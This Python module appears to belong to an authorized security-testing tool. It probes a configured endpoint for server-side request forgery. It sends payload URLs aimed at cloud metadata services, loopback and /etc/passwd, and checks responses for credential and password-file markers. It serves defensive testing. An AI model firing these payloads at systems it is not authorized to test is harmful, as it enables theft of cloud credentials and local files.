"""Attack: SSRF — Server-Side Request Forgery. The app fetches a URL the user
supplies (image import, link preview, webhook, PDF-from-URL), and the attacker
points it at the server's own internal surface: cloud metadata (169.254.169.254),
localhost, internal services, or file:// for local files.

Active, so it runs only when the target carries an `ssrf` config (which endpoint,
which field). nissayon never contacts the internal targets itself — it asks the
TARGET app to, which is the whole point, and only on an authorized target.

Two detection modes, because SSRF is often blind:
  - in-band: the app echoes the fetched content back → `reflects_internal` (pure,
    tested) catches metadata/file markers in the response. Strong, low-FP signal.
  - out-of-band: an optional `canary` URL you control; the attack fires it and you
    confirm by a hit on your own listener. The tool can't see that hit, so it only
    reports that it fired — a hit on your side is the confirmation.
"""
from __future__ import annotations

import urllib.parse

from ..attack import Attack, Finding, register

# Internal targets a vulnerable fetcher will happily reach. The app makes these
# requests, not nissayon.
INTERNAL_TARGETS = [
    "http://169.254.169.254/latest/meta-data/",                 # AWS/Azure IMDS
    "http://metadata.google.internal/computeMetadata/v1/",      # GCP metadata
    "http://127.0.0.1/",                                        # loopback services
    "file:///etc/passwd",                                       # SSRF -> local file read
]

# Strings that, echoed back, prove the server fetched an internal resource.
LEAK_MARKERS = [
    "ami-id", "instance-id", "iam/security-credentials",  # AWS IMDS
    "computeMetadata", "access_token",                    # GCP / token leaks
    "root:x:0:0",                                         # /etc/passwd
]


def reflects_internal(body, markers=LEAK_MARKERS) -> tuple[bool, str]:
    """Pure: does the response echo content only reachable from inside the server?
    A marker present means the app fetched the supplied internal URL and returned
    it — confirmed SSRF. Absence is not proof of safety (SSRF can be blind)."""
    text = body or ""
    for m in markers:
        if m in text:
            return True, f"response echoed internal-only content ({m!r}) — the server fetched the supplied URL"
    return False, "no internal content reflected (note: blind SSRF would not reflect — check an OOB canary)"


@register
class SsrfAttack(Attack):
    name = "ssrf"

    def run(self, target) -> list[Finding]:
        cfg = getattr(target, "ssrf", None)
        if not cfg:
            return []  # no ssrf endpoint configured; nothing to attack

        param = cfg.get("param", "url")
        method = (cfg.get("method") or "GET").upper()
        markers = cfg.get("markers") or LEAK_MARKERS
        targets = cfg.get("internal_targets") or INTERNAL_TARGETS

        findings: list[Finding] = []

        # Optional out-of-band canary: fire it; the confirmation is on your listener.
        canary = cfg.get("canary")
        if canary:
            self._send(target, cfg["path"], param, method, canary)
            findings.append(Finding(
                "ssrf", cfg["path"], "info", passed=True, defense_id="ssrf",
                detail=f"fired out-of-band canary {canary!r} — a hit on your listener confirms blind SSRF",
            ))

        for t in targets:
            resp = self._send(target, cfg["path"], param, method, t)
            leaked, reason = reflects_internal(resp.body, markers)
            findings.append(Finding(
                "ssrf", f"{cfg['path']} [{param}={t}]", "high",
                passed=not leaked, defense_id="ssrf", detail=reason,
            ))
        return findings

    @staticmethod
    def _send(target, path, param, method, value):
        if method == "POST":
            return target.post_json(path, {param: value})
        query = urllib.parse.urlencode({param: value})
        sep = "&" if "?" in path else "?"
        return target.get(f"{path}{sep}{query}")
